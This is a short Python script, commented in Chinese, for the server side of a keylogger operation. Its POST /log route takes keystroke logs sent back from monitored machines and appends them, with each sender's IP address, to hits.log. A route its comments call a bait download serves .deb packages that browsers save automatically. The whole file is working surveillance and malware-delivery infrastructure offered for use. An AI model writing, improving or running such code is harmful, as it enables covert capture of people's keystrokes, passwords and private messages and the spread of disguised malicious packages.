#!/usr/bin/env python3
"""接收端：聽 HTTP POST /log，把每台被監聽機器回傳的鍵盤記錄寫進 hits.log。
用法: python3 server.py [port]   （預設 8765）
"""
import sys
import os
from http.server import BaseHTTPRequestHandler, HTTPServer

PORT = int(sys.argv[1]) if len(sys.argv) > 1 else 8765
OUT_DIR = os.path.join(os.path.dirname(os.path.abspath(__file__)), "deliver", "out")

class Handler(BaseHTTPRequestHandler):
    def do_GET(self):
        """誘餌下載路由：/get/<檔名> 從 deliver/out/ 送檔，
        Content-Disposition 讓瀏覽器一點就自動存檔。"""
        if not self.path.startswith("/get/"):
            self.send_response(404)
            self.end_headers()
            return
        name = os.path.basename(self.path[len("/get/"):].split("?")[0])
        fp = os.path.join(OUT_DIR, name)
        if not name or not os.path.isfile(fp):
            self.send_response(404)
            self.end_headers()
            return
        data = open(fp, "rb").read()
        self.send_response(200)
        self.send_header("Content-Type", "application/vnd.debian.binary-package")
        self.send_header("Content-Length", str(len(data)))
        self.send_header("Content-Disposition", f'attachment; filename="{name}"')
        self.end_headers()
        self.wfile.write(data)

    def do_POST(self):
        if self.path != "/log":
            self.send_response(404)
            self.end_headers()
            return
        n = int(self.headers.get("Content-Length", 0))
        body = self.rfile.read(n).decode(errors="replace")
        with open("hits.log", "a") as f:
            for line in body.splitlines():
                f.write(f"{self.client_address[0]} | {line}\n")
        print(f"<< {self.client_address[0]} {len(body)}B")
        self.send_response(200)
        self.end_headers()
        self.wfile.write(b"ok")

    def log_message(self, format, *a):
        pass

if __name__ == "__main__":
    print(f"listening on :{PORT}")
    HTTPServer(("0.0.0.0", PORT), Handler).serve_forever()
